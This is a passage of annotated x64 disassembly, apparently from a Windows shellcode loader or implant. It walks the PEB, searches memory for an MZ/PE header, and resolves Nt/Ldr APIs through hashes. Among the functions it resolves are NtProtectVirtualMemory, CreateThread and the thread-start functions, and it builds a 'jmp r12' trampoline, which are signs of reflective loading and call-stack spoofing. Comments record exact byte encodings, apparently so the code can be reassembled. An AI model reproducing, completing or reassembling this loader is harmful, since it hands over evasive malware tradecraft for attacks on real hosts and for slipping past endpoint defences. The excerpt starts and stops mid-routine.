00001edd: 48 8b 4a 08                mov rcx, qword ptr [rdx + 8]
00001ee1: 48 89 55 18                mov qword ptr [rbp + 0x18], rdx
00001ee5: 4c 89 45 20                mov qword ptr [rbp + 0x20], r8
00001ee9: 83 f9 0b                   cmp ecx, 0xb
00001eec: 7f 33                      jg 0x1f21
00001eee: ba 0b 00 00 00             mov edx, 0xb
00001ef3: 4c 63 c1                   movsxd r8, ecx
00001ef6: 48 8b 45 18                mov rax, qword ptr [rbp + 0x18]
00001efa: 48 8b 75 18                mov rsi, qword ptr [rbp + 0x18]
00001efe: 29 ca                      sub edx, ecx
00001f00: 4c 01 c2                   add rdx, r8
00001f03: 4a 8d 04 c0                lea rax, [rax + r8*8]
00001f07: 48 8d 54 d6 08             lea rdx, [rsi + rdx*8 + 8]
00001f0c: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00001f10: 48 c7 40 10 00 00 00 00    mov qword ptr [rax + 0x10], 0
00001f18: 48 83 c0 08                add rax, 8
00001f1c: 48 39 c2                   cmp rdx, rax
00001f1f: 75 ef                      jne 0x1f10
00001f21: 48 8b 45 20                mov rax, qword ptr [rbp + 0x20]
00001f25: 49 83 bf f0 00 00 00 00    cmp qword ptr [r15 + 0xf0], 0
00001f2d: c7 00 00 00 00 00          mov dword ptr [rax], 0
00001f33: 0f 84 b7 04 00 00          je 0x23f0
00001f39: 49 83 bf f8 00 00 00 00    cmp qword ptr [r15 + 0xf8], 0
00001f41: 0f 84 c9 03 00 00          je 0x2310
00001f47: 49 8d 87 08 02 00 00       lea rax, [r15 + 0x208]
00001f4e: 49 83 bf f0 01 00 00 00    cmp qword ptr [r15 + 0x1f0], 0
00001f56: 48 89 44 24 38             mov qword ptr [rsp + 0x38], rax
00001f5b: 0f 84 df 03 00 00          je 0x2340
00001f61: 49 8b 97 f0 00 00 00       mov rdx, qword ptr [r15 + 0xf0]
00001f68: be 08 00 00 00             mov esi, 8
00001f6d: 48 85 d2                   test rdx, rdx
00001f70: 74 0e                      je 0x1f80
00001f72: 4c 89 f9                   mov rcx, r15
00001f75: e8 a6 f5 ff ff             call 0x1520
00001f7a: 89 c6                      mov esi, eax
00001f7c: 48 83 c6 08                add rsi, 8
00001f80: 48 c7 44 24 48 08 00 00 00 mov qword ptr [rsp + 0x48], 8
00001f89: 49 8b 97 f8 00 00 00       mov rdx, qword ptr [r15 + 0xf8]
00001f90: 48 85 d2                   test rdx, rdx
00001f93: 74 14                      je 0x1fa9
00001f95: 4c 89 f9                   mov rcx, r15
00001f98: e8 83 f5 ff ff             call 0x1520
00001f9d: 41 89 c5                   mov r13d, eax
00001fa0: 49 8d 45 08                lea rax, [r13 + 8]
00001fa4: 48 89 44 24 48             mov qword ptr [rsp + 0x48], rax
00001fa9: 48 c7 44 24 40 08 00 00 00 mov qword ptr [rsp + 0x40], 8
00001fb2: 49 8b 97 08 02 00 00       mov rdx, qword ptr [r15 + 0x208]
00001fb9: 48 85 d2                   test rdx, rdx
00001fbc: 74 14                      je 0x1fd2
00001fbe: 4c 89 f9                   mov rcx, r15
00001fc1: e8 5a f5 ff ff             call 0x1520
00001fc6: 41 89 c6                   mov r14d, eax
00001fc9: 49 8d 46 08                lea rax, [r14 + 8]
00001fcd: 48 89 44 24 40             mov qword ptr [rsp + 0x40], rax
00001fd2: 45 8b 97 18 02 00 00       mov r10d, dword ptr [r15 + 0x218]
00001fd9: 48 03 74 24 48             add rsi, qword ptr [rsp + 0x48]
00001fde: 48 03 74 24 40             add rsi, qword ptr [rsp + 0x40]
00001fe3: 45 85 d2                   test r10d, r10d
00001fe6: 7e 38                      jle 0x2020
00001fe8: 31 db                      xor ebx, ebx
00001fea: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001ff0: 49 8b 94 df 20 02 00 00    mov rdx, qword ptr [r15 + rbx*8 + 0x220]
00001ff8: b8 08 00 00 00             mov eax, 8
00001ffd: 48 85 d2                   test rdx, rdx
00002000: 74 0e                      je 0x2010
00002002: 4c 89 f9                   mov rcx, r15
00002005: e8 16 f5 ff ff             call 0x1520
0000200a: 89 c0                      mov eax, eax
0000200c: 48 83 c0 08                add rax, 8
00002010: 48 01 c6                   add rsi, rax
00002013: 48 83 c3 01                add rbx, 1
00002017: 41 39 9f 18 02 00 00       cmp dword ptr [r15 + 0x218], ebx
0000201e: 7f d0                      jg 0x1ff0
00002020: 89 f2                      mov edx, esi
00002022: 31 c9                      xor ecx, ecx
00002024: e8 27 fd ff ff             call 0x1d50
00002029: 45 8b 8f 18 02 00 00       mov r9d, dword ptr [r15 + 0x218]
00002030: 49 89 c4                   mov r12, rax
00002033: 48 89 c3                   mov rbx, rax
00002036: 45 85 c9                   test r9d, r9d
00002039: 74 5b                      je 0x2096
0000203b: 7e 59                      jle 0x2096
0000203d: 4d 8d af 20 02 00 00       lea r13, [r15 + 0x220]
00002044: 31 ff                      xor edi, edi
00002046: 31 db                      xor ebx, ebx
00002048: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00002050: 49 8b 55 00                mov rdx, qword ptr [r13]
00002054: 41 be 08 00 00 00          mov r14d, 8
0000205a: 48 85 d2                   test rdx, rdx
0000205d: 74 0f                      je 0x206e
0000205f: 4c 89 f9                   mov rcx, r15
00002062: e8 b9 f4 ff ff             call 0x1520
00002067: 41 89 c6                   mov r14d, eax
0000206a: 49 83 c6 08                add r14, 8
0000206e: 49 8d 0c 1c                lea rcx, [r12 + rbx]
00002072: 4c 89 ea                   mov rdx, r13
00002075: 41 b8 08 00 00 00          mov r8d, 8
0000207b: 4c 01 f3                   add rbx, r14
0000207e: e8 1d 0f 00 00             call 0x2fa0
00002083: 83 c7 01                   add edi, 1
00002086: 49 83 c5 08                add r13, 8
0000208a: 41 39 bf 18 02 00 00       cmp dword ptr [r15 + 0x218], edi
00002091: 7f bd                      jg 0x2050
00002093: 4c 01 e3                   add rbx, r12
00002096: 48 8b 54 24 38             mov rdx, qword ptr [rsp + 0x38]
0000209b: 48 89 d9                   mov rcx, rbx
0000209e: 41 b8 08 00 00 00          mov r8d, 8
000020a4: 4c 8d 74 24 70             lea r14, [rsp + 0x70]
000020a9: e8 f2 0e 00 00             call 0x2fa0
000020ae: 48 8b 7c 24 40             mov rdi, qword ptr [rsp + 0x40]
000020b3: 49 8d 97 f8 00 00 00       lea rdx, [r15 + 0xf8]
000020ba: 41 b8 08 00 00 00          mov r8d, 8
000020c0: 48 8d 0c 3b                lea rcx, [rbx + rdi]
000020c4: e8 d7 0e 00 00             call 0x2fa0
000020c9: 4c 8b 6c 24 48             mov r13, qword ptr [rsp + 0x48]
000020ce: 49 8d 97 f0 00 00 00       lea rdx, [r15 + 0xf0]
000020d5: 41 b8 08 00 00 00          mov r8d, 8
000020db: 49 01 fd                   add r13, rdi
000020de: 48 8d 7c 24 58             lea rdi, [rsp + 0x58]
000020e3: 4a 8d 0c 2b                lea rcx, [rbx + r13]
000020e7: e8 b4 0e 00 00             call 0x2fa0
000020ec: b8 02 ff ff ff             mov eax, 0xffffff02
000020f1: 48 89 7c 24 48             mov qword ptr [rsp + 0x48], rdi
000020f6: 49 8b 9f 10 02 00 00       mov rbx, qword ptr [r15 + 0x210]
000020fd: 66 89 44 24 58             mov word ptr [rsp + 0x58], ax
00002102: 48 8d 44 24 5b             lea rax, [rsp + 0x5b]
00002107: 48 8d 7c 24 68             lea rdi, [rsp + 0x68]
0000210c: ba 02 ff ff ff             mov edx, 0xffffff02
00002111: 48 89 84 24 98 00 00 00    mov qword ptr [rsp + 0x98], rax
00002119: 48 8d 44 24 5e             lea rax, [rsp + 0x5e]
0000211e: b9 02 ff ff ff             mov ecx, 0xffffff02
00002123: 49 89 f9                   mov r9, rdi
00002126: 41 b8 02 ff ff ff          mov r8d, 0xffffff02
0000212c: 48 89 84 24 a0 00 00 00    mov qword ptr [rsp + 0xa0], rax
00002134: 48 8d 44 24 61             lea rax, [rsp + 0x61]
00002139: 48 89 df                   mov rdi, rbx
0000213c: 48 89 84 24 a8 00 00 00    mov qword ptr [rsp + 0xa8], rax
00002144: 48 8d 44 24 64             lea rax, [rsp + 0x64]
00002149: 48 89 84 24 b0 00 00 00    mov qword ptr [rsp + 0xb0], rax
00002151: 49 8b 47 10                mov rax, qword ptr [r15 + 0x10]
00002155: c6 44 24 5a e3             mov byte ptr [rsp + 0x5a], 0xe3
0000215a: 48 89 44 24 78             mov qword ptr [rsp + 0x78], rax
0000215f: 49 8b 47 08                mov rax, qword ptr [r15 + 8]
00002163: 66 89 54 24 5b             mov word ptr [rsp + 0x5b], dx
00002168: 48 89 84 24 80 00 00 00    mov qword ptr [rsp + 0x80], rax
00002170: 49 8b 07                   mov rax, qword ptr [r15]
00002173: c6 44 24 5d e5             mov byte ptr [rsp + 0x5d], 0xe5
00002178: 48 89 84 24 88 00 00 00    mov qword ptr [rsp + 0x88], rax
00002180: 48 8d 84 24 90 00 00 00    lea rax, [rsp + 0x90]
00002188: 66 89 4c 24 5e             mov word ptr [rsp + 0x5e], cx
0000218d: 48 89 c3                   mov rbx, rax
00002190: c6 44 24 60 e7             mov byte ptr [rsp + 0x60], 0xe7
00002195: 66 44 89 44 24 61          mov word ptr [rsp + 0x61], r8w
0000219b: c6 44 24 63 e6             mov byte ptr [rsp + 0x63], 0xe6
000021a0: c7 44 24 64 03 41 ff e4    mov dword ptr [rsp + 0x64], 0xe4ff4103
000021a8: 48 c7 44 24 68 00 00 00 00 mov qword ptr [rsp + 0x68], 0
000021b1: 48 89 74 24 40             mov qword ptr [rsp + 0x40], rsi
000021b6: 48 85 ff                   test rdi, rdi
000021b9: 75 11                      jne 0x21cc
000021bb: 49 83 c6 08                add r14, 8
000021bf: 4c 39 f3                   cmp rbx, r14
000021c2: 74 3c                      je 0x2200
000021c4: 49 8b 3e                   mov rdi, qword ptr [r14]
000021c7: 48 85 ff                   test rdi, rdi
000021ca: 74 ef                      je 0x21bb
000021cc: 48 8b 44 24 48             mov rax, qword ptr [rsp + 0x48]
000021d1: 45 31 ed                   xor r13d, r13d
000021d4: 44 0f b6 00                movzx r8d, byte ptr [rax]
000021d8: 48 8d 50 01                lea rdx, [rax + 1]
000021dc: 48 89 f9                   mov rcx, rdi
000021df: e8 0c ef ff ff             call 0x10f0
000021e4: 48 8b 54 24 68             mov rdx, qword ptr [rsp + 0x68]
000021e9: 48 85 d2                   test rdx, rdx
000021ec: 75 52                      jne 0x2240
000021ee: 49 83 c5 01                add r13, 1
000021f2: 49 83 fd 05                cmp r13, 5
000021f6: 74 c3                      je 0x21bb
000021f8: 4a 8b 04 eb                mov rax, qword ptr [rbx + r13*8]
000021fc: eb d6                      jmp 0x21d4
000021fe: 66 90                      nop   ; GAS-encoding override (exact bytes)
00002200: 45 31 ed                   xor r13d, r13d
00002203: 4d 85 e4                   test r12, r12
00002206: 74 1d                      je 0x2225
00002208: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002211: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002215: 4d 89 e0                   mov r8, r12
00002218: 31 d2                      xor edx, edx
0000221a: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
0000221e: 41 ff 97 c8 00 00 00       call qword ptr [r15 + 0xc8]
00002225: 48 8d 65 c8                lea rsp, [rbp - 0x38]
00002229: 4c 89 e8                   mov rax, r13
0000222c: 5b                         pop rbx
0000222d: 5e                         pop rsi
0000222e: 5f                         pop rdi
0000222f: 41 5c                      pop r12
00002231: 41 5d                      pop r13
00002233: 41 5e                      pop r14
00002235: 41 5f                      pop r15
00002237: 5d                         pop rbp
00002238: c3                         ret
00002239: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00002240: 48 8b 45 20                mov rax, qword ptr [rbp + 0x20]
00002244: 4c 89 f9                   mov rcx, r15
00002247: 4c 89 cf                   mov rdi, r9
0000224a: 48 8b 74 24 40             mov rsi, qword ptr [rsp + 0x40]
0000224f: c7 00 01 00 00 00          mov dword ptr [rax], 1
00002255: e8 c6 f2 ff ff             call 0x1520
0000225a: 31 c9                      xor ecx, ecx
0000225c: 48 c7 84 24 c0 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xc0], 0
00002268: 48 c7 84 24 d8 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xd8], 0
00002274: 89 c3                      mov ebx, eax
00002276: 49 63 c5                   movsxd rax, r13d
00002279: 48 8d 54 1e 08             lea rdx, [rsi + rbx + 8]
0000227e: 48 89 84 24 d0 00 00 00    mov qword ptr [rsp + 0xd0], rax
00002286: 48 89 94 24 e0 00 00 00    mov qword ptr [rsp + 0xe0], rdx
0000228e: 48 89 84 24 c8 00 00 00    mov qword ptr [rsp + 0xc8], rax
00002296: e8 b5 fa ff ff             call 0x1d50
0000229b: 48 89 fa                   mov rdx, rdi
0000229e: 41 b8 08 00 00 00          mov r8d, 8
000022a4: 48 89 c1                   mov rcx, rax
000022a7: 48 89 84 24 d8 00 00 00    mov qword ptr [rsp + 0xd8], rax
000022af: e8 ec 0c 00 00             call 0x2fa0
000022b4: 48 8b 84 24 d8 00 00 00    mov rax, qword ptr [rsp + 0xd8]
000022bc: 49 89 f0                   mov r8, rsi
000022bf: 4c 89 e2                   mov rdx, r12
000022c2: 48 8d 4c 03 08             lea rcx, [rbx + rax + 8]
000022c7: e8 d4 0c 00 00             call 0x2fa0
000022cc: 48 8b 4d 18                mov rcx, qword ptr [rbp + 0x18]
000022d0: 48 8d 94 24 c0 00 00 00    lea rdx, [rsp + 0xc0]
000022d8: e8 ab de ff ff             call 0x188
000022dd: 4c 8b 84 24 d8 00 00 00    mov r8, qword ptr [rsp + 0xd8]
000022e5: 31 d2                      xor edx, edx
000022e7: 49 89 c5                   mov r13, rax
000022ea: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
000022f3: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
000022f7: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
000022fb: 41 ff 97 c8 00 00 00       call qword ptr [r15 + 0xc8]
00002302: e9 fc fe ff ff             jmp 0x2203
00002307: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00002310: 4d 8b 47 08                mov r8, qword ptr [r15 + 8]
00002314: ba 6a 5c ad 97             mov edx, 0x97ad5c6a   ; API hash 0x97ad5c6a -> BaseThreadInitThunk
00002319: 4c 89 f9                   mov rcx, r15
0000231c: e8 9f ec ff ff             call 0xfc0
00002321: 49 89 87 f8 00 00 00       mov qword ptr [r15 + 0xf8], rax
00002328: 48 89 c1                   mov rcx, rax
0000232b: e8 f0 f0 ff ff             call 0x1420
00002330: 49 89 87 f8 00 00 00       mov qword ptr [r15 + 0xf8], rax
00002337: e9 0b fc ff ff             jmp 0x1f47
0000233c: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00002340: 4d 8b 07                   mov r8, qword ptr [r15]
00002343: ba dd ee 61 bc             mov edx, 0xbc61eedd   ; API hash 0xbc61eedd -> NtQueryInformationThread
00002348: 4c 89 f9                   mov rcx, r15
0000234b: e8 70 ec ff ff             call 0xfc0
00002350: 31 d2                      xor edx, edx
00002352: 41 b8 01 00 00 00          mov r8d, 1
00002358: 49 89 87 f0 01 00 00       mov qword ptr [r15 + 0x1f0], rax
0000235f: 48 89 c1                   mov rcx, rax
00002362: e8 09 f5 ff ff             call 0x1870
00002367: 49 8b 8f f0 01 00 00       mov rcx, qword ptr [r15 + 0x1f0]
0000236e: 66 41 89 87 f8 01 00 00    mov word ptr [r15 + 0x1f8], ax
00002376: e8 25 f1 ff ff             call 0x14a0
0000237b: c7 44 24 20 08 00 00 00    mov dword ptr [rsp + 0x20], 8
00002383: 4c 89 f9                   mov rcx, r15
00002386: 4d 8d 8f 08 02 00 00       lea r9, [r15 + 0x208]
0000238d: 49 89 87 00 02 00 00       mov qword ptr [r15 + 0x200], rax
00002394: 41 b8 09 00 00 00          mov r8d, 9
0000239a: 48 c7 c2 fe ff ff ff       mov rdx, 0xfffffffffffffffe
000023a1: 48 c7 44 24 28 00 00 00 00 mov qword ptr [rsp + 0x28], 0
000023aa: e8 51 17 00 00             call 0x3b00
000023af: 85 c0                      test eax, eax
000023b1: 0f 85 aa fb ff ff          jne 0x1f61
000023b7: 49 8b 8f 08 02 00 00       mov rcx, qword ptr [r15 + 0x208]
000023be: 48 85 c9                   test rcx, rcx
000023c1: 0f 84 9a fb ff ff          je 0x1f61
000023c7: 48 b8 ff ff ff ff ef 7f 00 00 movabs rax, 0x7fefffffffff
000023d1: 48 39 c1                   cmp rcx, rax
000023d4: 7e 45                      jle 0x241b
000023d6: e8 45 f0 ff ff             call 0x1420
000023db: 49 89 87 08 02 00 00       mov qword ptr [r15 + 0x208], rax
000023e2: e9 7a fb ff ff             jmp 0x1f61
000023e7: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000023f0: 4d 8b 07                   mov r8, qword ptr [r15]
000023f3: ba ad db 03 44             mov edx, 0x4403dbad   ; API hash 0x4403dbad -> RtlUserThreadStart
000023f8: 4c 89 f9                   mov rcx, r15
000023fb: e8 c0 eb ff ff             call 0xfc0
00002400: 49 89 87 f0 00 00 00       mov qword ptr [r15 + 0xf0], rax
00002407: 48 89 c1                   mov rcx, rax
0000240a: e8 11 f0 ff ff             call 0x1420
0000240f: 49 89 87 f0 00 00 00       mov qword ptr [r15 + 0xf0], rax
00002416: e9 1e fb ff ff             jmp 0x1f39
0000241b: 4d 8b 07                   mov r8, qword ptr [r15]
0000241e: 4c 89 f9                   mov rcx, r15
00002421: ba d8 8a 7f 7d             mov edx, 0x7d7f8ad8   ; API hash 0x7d7f8ad8 -> RtlInitializeResource
00002426: e8 95 eb ff ff             call 0xfc0
0000242b: 49 89 87 08 02 00 00       mov qword ptr [r15 + 0x208], rax
00002432: 48 89 c1                   mov rcx, rax
00002435: eb 9f                      jmp 0x23d6
00002437: 90                         nop
00002438: 90                         nop
00002439: 90                         nop
0000243a: 90                         nop
0000243b: 90                         nop
0000243c: 90                         nop
0000243d: 90                         nop
0000243e: 90                         nop
0000243f: 90                         nop
00002440: 55                         push rbp
00002441: 49 89 ca                   mov r10, rcx
00002444: 31 c0                      xor eax, eax
00002446: b9 63 00 00 00             mov ecx, 0x63
0000244b: 48 89 e5                   mov rbp, rsp
0000244e: 41 56                      push r14
00002450: 41 55                      push r13
00002452: 41 54                      push r12
00002454: 57                         push rdi
00002455: 56                         push rsi
00002456: 53                         push rbx
00002457: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
0000245b: 48 81 ec 20 05 00 00       sub rsp, 0x520
00002462: 4c 8d a4 24 00 02 00 00    lea r12, [rsp + 0x200]
0000246a: 4c 89 e7                   mov rdi, r12
0000246d: f3 48 ab                   rep stosq qword ptr [rdi], rax
00002470: 89 d0                      mov eax, edx
00002472: 4c 89 94 24 e0 04 00 00    mov qword ptr [rsp + 0x4e0], r10
0000247a: 48 89 84 24 e8 04 00 00    mov qword ptr [rsp + 0x4e8], rax
00002482: 4c 89 84 24 f0 04 00 00    mov qword ptr [rsp + 0x4f0], r8
0000248a: 4c 89 8c 24 f8 04 00 00    mov qword ptr [rsp + 0x4f8], r9
00002492: e8 01 dc ff ff             call 0x98
00002497: 48 89 84 24 d8 04 00 00    mov qword ptr [rsp + 0x4d8], rax
0000249f: 65 48 8b 14 25 60 00 00 00 mov rdx, qword ptr gs:[0x60]
000024a8: 0f b6 82 bc 00 00 00       movzx eax, byte ptr [rdx + 0xbc]
000024af: 83 e0 70                   and eax, 0x70
000024b2: 3c 70                      cmp al, 0x70
000024b4: 0f 84 81 04 00 00          je 0x293b
000024ba: 4c 8b 42 18                mov r8, qword ptr [rdx + 0x18]
000024be: eb 04                      jmp 0x24c4
000024c0: 49 83 e8 01                sub r8, 1
000024c4: 66 41 81 38 4d 5a          cmp word ptr [r8], 0x5a4d   ; literal "MZ"
000024ca: 75 f4                      jne 0x24c0
000024cc: 49 63 40 3c                movsxd rax, dword ptr [r8 + 0x3c]
000024d0: 48 8d 50 c0                lea rdx, [rax - 0x40]
000024d4: 48 81 fa bf 03 00 00       cmp rdx, 0x3bf
000024db: 77 e3                      ja 0x24c0
000024dd: 41 81 3c 00 50 45 00 00    cmp dword ptr [r8 + rax], 0x4550
000024e5: 75 d9                      jne 0x24c0
000024e7: ba 10 39 1f ce             mov edx, 0xce1f3910   ; API hash 0xce1f3910 -> NtProtectVirtualMemory
000024ec: 4c 89 e1                   mov rcx, r12
000024ef: 4c 89 84 24 00 02 00 00    mov qword ptr [rsp + 0x200], r8
000024f7: e8 c4 ea ff ff             call 0xfc0
000024fc: 41 b8 01 00 00 00          mov r8d, 1
00002502: 31 d2                      xor edx, edx
00002504: 48 89 c1                   mov rcx, rax
00002507: 48 89 84 24 48 03 00 00    mov qword ptr [rsp + 0x348], rax
0000250f: e8 5c f3 ff ff             call 0x1870
00002514: 48 8b 8c 24 48 03 00 00    mov rcx, qword ptr [rsp + 0x348]
0000251c: 66 89 84 24 50 03 00 00    mov word ptr [rsp + 0x350], ax
00002524: e8 77 ef ff ff             call 0x14a0
00002529: 4c 8b 84 24 00 02 00 00    mov r8, qword ptr [rsp + 0x200]
00002531: ba 52 09 2a 6e             mov edx, 0x6e2a0952   ; API hash 0x6e2a0952 -> NtFlushInstructionCache
00002536: 4c 89 e1                   mov rcx, r12
00002539: 48 89 84 24 58 03 00 00    mov qword ptr [rsp + 0x358], rax
00002541: e8 7a ea ff ff             call 0xfc0
00002546: 41 b8 01 00 00 00          mov r8d, 1
0000254c: 31 d2                      xor edx, edx
0000254e: 48 89 c1                   mov rcx, rax
00002551: 48 89 84 24 78 03 00 00    mov qword ptr [rsp + 0x378], rax
00002559: e8 12 f3 ff ff             call 0x1870
0000255e: 48 8b 8c 24 78 03 00 00    mov rcx, qword ptr [rsp + 0x378]
00002566: 66 89 84 24 80 03 00 00    mov word ptr [rsp + 0x380], ax
0000256e: e8 2d ef ff ff             call 0x14a0
00002573: 4c 8b 84 24 00 02 00 00    mov r8, qword ptr [rsp + 0x200]
0000257b: ba cb 8e d3 7c             mov edx, 0x7cd38ecb   ; API hash 0x7cd38ecb -> RtlFreeHeap
00002580: 4c 89 e1                   mov rcx, r12
00002583: 48 89 84 24 88 03 00 00    mov qword ptr [rsp + 0x388], rax
0000258b: e8 30 ea ff ff             call 0xfc0
00002590: 4c 8b 84 24 00 02 00 00    mov r8, qword ptr [rsp + 0x200]
00002598: ba 4c 6c 1b 45             mov edx, 0x451b6c4c   ; API hash 0x451b6c4c -> LdrGetDllHandleEx
0000259d: 4c 89 e1                   mov rcx, r12
000025a0: 48 89 84 24 c8 02 00 00    mov qword ptr [rsp + 0x2c8], rax
000025a8: e8 13 ea ff ff             call 0xfc0
000025ad: 4c 8b 84 24 00 02 00 00    mov r8, qword ptr [rsp + 0x200]
000025b5: ba 25 f8 e6 12             mov edx, 0x12e6f825   ; API hash 0x12e6f825 -> LdrGetProcedureAddress
000025ba: 4c 89 e1                   mov rcx, r12
000025bd: 48 89 84 24 e0 02 00 00    mov qword ptr [rsp + 0x2e0], rax
000025c5: e8 f6 e9 ff ff             call 0xfc0
000025ca: 4c 8b 84 24 00 02 00 00    mov r8, qword ptr [rsp + 0x200]
000025d2: ba f4 ba fd 45             mov edx, 0x45fdbaf4   ; API hash 0x45fdbaf4 -> RtlExitUserThread
000025d7: 4c 89 e1                   mov rcx, r12
000025da: 48 89 84 24 d8 02 00 00    mov qword ptr [rsp + 0x2d8], rax
000025e2: e8 d9 e9 ff ff             call 0xfc0
000025e7: 41 b8 01 00 00 00          mov r8d, 1
000025ed: ba 5a 3d 6e fe             mov edx, 0xfe6e3d5a   ; module-name hash 0xfe6e3d5a -> kernel32.dll
000025f2: 31 c9                      xor ecx, ecx
000025f4: 48 89 84 24 c0 02 00 00    mov qword ptr [rsp + 0x2c0], rax
000025fc: 48 c7 44 24 40 00 00 00 00 mov qword ptr [rsp + 0x40], 0
00002605: 48 c7 44 24 48 00 00 00 00 mov qword ptr [rsp + 0x48], 0
0000260e: e8 6d eb ff ff             call 0x1180
00002613: 48 89 c1                   mov rcx, rax
00002616: 48 89 44 24 48             mov qword ptr [rsp + 0x48], rax
0000261b: e8 90 0a 00 00             call 0x30b0
00002620: 4c 8d 4c 24 40             lea r9, [rsp + 0x40]
00002625: 45 31 c0                   xor r8d, r8d
00002628: 31 d2                      xor edx, edx
0000262a: 01 c0                      add eax, eax
0000262c: b9 01 00 00 00             mov ecx, 1
00002631: 66 89 44 24 40             mov word ptr [rsp + 0x40], ax
00002636: 83 c0 02                   add eax, 2
00002639: 66 89 44 24 42             mov word ptr [rsp + 0x42], ax
0000263e: 48 8d 84 24 08 02 00 00    lea rax, [rsp + 0x208]
00002646: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
0000264b: ff 94 24 e0 02 00 00       call qword ptr [rsp + 0x2e0]
00002652: 41 b8 01 00 00 00          mov r8d, 1
00002658: ba 2f 7e f3 cf             mov edx, 0xcff37e2f   ; module-name hash 0xcff37e2f -> kernelbase.dll
0000265d: 31 c9                      xor ecx, ecx
0000265f: 48 c7 44 24 50 00 00 00 00 mov qword ptr [rsp + 0x50], 0
00002668: 48 c7 44 24 58 00 00 00 00 mov qword ptr [rsp + 0x58], 0
00002671: e8 0a eb ff ff             call 0x1180
00002676: 48 89 c1                   mov rcx, rax
00002679: 48 89 44 24 58             mov qword ptr [rsp + 0x58], rax
0000267e: e8 2d 0a 00 00             call 0x30b0
00002683: 4c 8d 4c 24 50             lea r9, [rsp + 0x50]
00002688: 45 31 c0                   xor r8d, r8d
0000268b: 31 d2                      xor edx, edx
0000268d: 01 c0                      add eax, eax
0000268f: b9 01 00 00 00             mov ecx, 1
00002694: 66 89 44 24 50             mov word ptr [rsp + 0x50], ax
00002699: 83 c0 02                   add eax, 2
0000269c: 66 89 44 24 52             mov word ptr [rsp + 0x52], ax
000026a1: 48 8d 84 24 10 02 00 00    lea rax, [rsp + 0x210]
000026a9: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
000026ae: ff 94 24 e0 02 00 00       call qword ptr [rsp + 0x2e0]
; --- wait logic: lazy-resolve WaitForSingleObject (API hash 0x7bd7a4ab) ---
000026b5: ba ab a4 d7 7b             mov edx, 0x7bd7a4ab   ; API hash 0x7bd7a4ab -> WaitForSingleObject
000026ba: 4c 89 e1                   mov rcx, r12
000026bd: 4c 8b 84 24 08 02 00 00    mov r8, qword ptr [rsp + 0x208]
000026c5: e8 f6 e8 ff ff             call 0xfc0
000026ca: 4c 8b 84 24 08 02 00 00    mov r8, qword ptr [rsp + 0x208]
000026d2: ba 71 c6 07 00             mov edx, 0x7c671   ; API hash 0x0007c671 -> CreateThread
000026d7: 4c 89 e1                   mov rcx, r12
000026da: 48 89 84 24 a8 02 00 00    mov qword ptr [rsp + 0x2a8], rax
000026e2: e8 d9 e8 ff ff             call 0xfc0
000026e7: 4c 89 e1                   mov rcx, r12
000026ea: 48 89 84 24 78 02 00 00    mov qword ptr [rsp + 0x278], rax
000026f2: e8 39 0a 00 00             call 0x3130
000026f7: 48 8b 55 30                mov rdx, qword ptr [rbp + 0x30]
000026fb: 4c 89 e1                   mov rcx, r12
000026fe: e8 0d 0c 00 00             call 0x3310
00002703: 48 8b 10                   mov rdx, qword ptr [rax]
00002706: 48 89 c3                   mov rbx, rax
00002709: 48 85 d2                   test rdx, rdx
0000270c: 0f 85 5e 03 00 00          jne 0x2a70
00002712: 8b 43 08                   mov eax, dword ptr [rbx + 8]
00002715: 85 c0                      test eax, eax
00002717: 0f 85 2d 02 00 00          jne 0x294a
0000271d: 48 8b 8c 24 c0 04 00 00    mov rcx, qword ptr [rsp + 0x4c0]
00002725: 48 85 c9                   test rcx, rcx
00002728: 0f 84 4f 03 00 00          je 0x2a7d
0000272e: e8 ed 08 00 00             call 0x3020
00002733: 41 89 c5                   mov r13d, eax
00002736: 48 8b 84 24 c0 04 00 00    mov rax, qword ptr [rsp + 0x4c0]
0000273e: 48 89 c7                   mov rdi, rax
00002741: 48 8b 8c 24 d0 04 00 00    mov rcx, qword ptr [rsp + 0x4d0]
00002749: 8b 94 24 d0 04 00 00       mov edx, dword ptr [rsp + 0x4d0]
00002750: 44 8b 84 24 08 05 00 00    mov r8d, dword ptr [rsp + 0x508]
00002758: 89 54 24 60                mov dword ptr [rsp + 0x60], edx
0000275c: 89 ce                      mov esi, ecx
0000275e: 45 85 c0                   test r8d, r8d
00002761: 74 46                      je 0x27a9
00002763: 48 85 c0                   test rax, rax
00002766: 0f 84 7a 03 00 00          je 0x2ae6
0000276c: 48 8b 8c 24 10 05 00 00    mov rcx, qword ptr [rsp + 0x510]
00002774: 44 89 6c 24 20             mov dword ptr [rsp + 0x20], r13d
00002779: 49 89 f9                   mov r9, rdi
0000277c: 48 89 ca                   mov rdx, rcx
0000277f: e8 7c da ff ff             call 0x200
00002784: 4c 8b 84 24 10 02 00 00    mov r8, qword ptr [rsp + 0x210]
0000278c: ba b8 5a 18 c5             mov edx, 0xc5185ab8   ; 0xc5185ab8: unresolved API hash (used with export resolver)
00002791: 4c 89 e1                   mov rcx, r12
00002794: e8 27 e8 ff ff             call 0xfc0
00002799: 48 89 84 24 b8 02 00 00    mov qword ptr [rsp + 0x2b8], rax
000027a1: 48 8b 84 24 c0 04 00 00    mov rax, qword ptr [rsp + 0x4c0]
000027a9: 48 85 c0                   test rax, rax
000027ac: 74 38                      je 0x27e6
000027ae: 45 85 ed                   test r13d, r13d
